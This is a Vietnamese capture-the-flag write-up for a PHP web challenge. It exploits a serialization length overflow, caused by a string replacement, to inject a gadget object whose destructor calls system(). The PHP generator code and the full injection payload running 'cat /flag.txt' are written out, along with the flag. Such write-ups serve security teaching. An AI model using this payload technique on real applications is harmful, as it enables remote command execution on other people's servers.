# Slopped Wishing Well Revenged
| Competition | WannaGame Freshman 2026 |
|:-:|:-:|
| Category | Web Exploitation |
| Vulnerability | PHP Object Injection |
## Solution

Source code của web có class **SixSeven** có thể chạy command nên cần khai thác class này

<img width="676" height="472" alt="image" src="https://github.com/user-attachments/assets/799139d1-7633-43e2-817a-a5a6235a6c68" />

Trang web sử dụng hàm  `unserialize` mà hàm này có lỗ hỏng nổi tiếng là **PHP Object Injection**

<img width="327" height="22" alt="image" src="https://github.com/user-attachments/assets/5acddb47-a19a-44a2-a2f3-71749aedbd8f" />

Với class **Wish** có `name` là **admin** và `wish` là **president**, hàm `serialize` sẽ tạo ra chuỗi có format là `data:length:name` như sau

<img width="1630" height="346" alt="image" src="https://github.com/user-attachments/assets/d75a99fe-1cdb-4b2b-a9b6-d0920e56f9f1" />


Mỗi khi `name` hoặc `wish` của class **Wish** chứa `devobass`, nó sẽ bị thay thế bởi `idontlikethis`

<img width="716" height="547" alt="image" src="https://github.com/user-attachments/assets/5ed23732-07e8-41ed-8874-9e5324e56018" />

Code chỉ thay thế chuỗi đã bị **serialize** nhưng `devobass` có độ dài là 8, `idontlikethis` có độ dài là 13

⟹ Có thể khai thác bằng cách nhập `devobass` nhiều nhất sao cho có thể chèn class **SixSeven** vào phần bị tràn để chạy command

Đọc file `Dockerfile` thấy flag nằm ở /flag.txt

<img width="263" height="162" alt="image" src="https://github.com/user-attachments/assets/6d05ffd1-27c9-4ba6-b1be-49b747c67df2" />

Đọc điều kiện để class **SixSeven** có thể chạy command, ta tạo chuỗi **serialize** bằng đoạn code **PHP** sau

```php
<?php
class SixSeven {
    public $data = null;

    public function __construct($data = null) {
        $this->data = $data;
    }

    public function __destruct() {
        if (
            is_array($this->data) &&
            isset($this->data['params'], $this->data['command']) &&
            $this->data['params'] === 'loveiswar'
        ) {
            system($this->data['command']);
        }
    }
}
$x=new SixSeven;
$x->data['params']='loveiswar';
$x->data['command']='cat /flag.txt';
echo serialize($x);
?>
```

Chuỗi serialize:
```
O:8:"SixSeven":1:{s:4:"data";a:2:{s:6:"params";s:9:"loveiswar";s:7:"command";s:13:"cat /flag.txt";}}
```

Ta cần tạo payload để nhập vào `name` với phần bị tràn là:
```
";s:4:"wish";O:8:"SixSeven":1:{s:4:"data";a:2:{s:6:"params";s:9:"loveiswar";s:7:"command";s:13:"cat /flag.txt";}}}
```

Chuỗi này có độ dài là 115. Gọi x là số lần lặp lại chuỗi `devobass`. Để web có thể đọc hết phần bị tràn, ta có 8x + 115 ≤ 13x ⇔ x ≥ 23

Vậy ta tạo payload:
```
[devobassx23]";s:4:"wish";O:8:"SixSeven":1:{s:4:"data";a:2:{s:6:"params";s:9:"loveiswar";s:7:"command";s:13:"cat /flag.txt";}}}
```

<img width="736" height="552" alt="image" src="https://github.com/user-attachments/assets/07612e43-c7b3-46ec-a00b-f4bb1aa796d3" />

## Flag
```
W1{hacked_by_devobass_ahrial_bi_lo_flag_sieu_oc_cho}
```
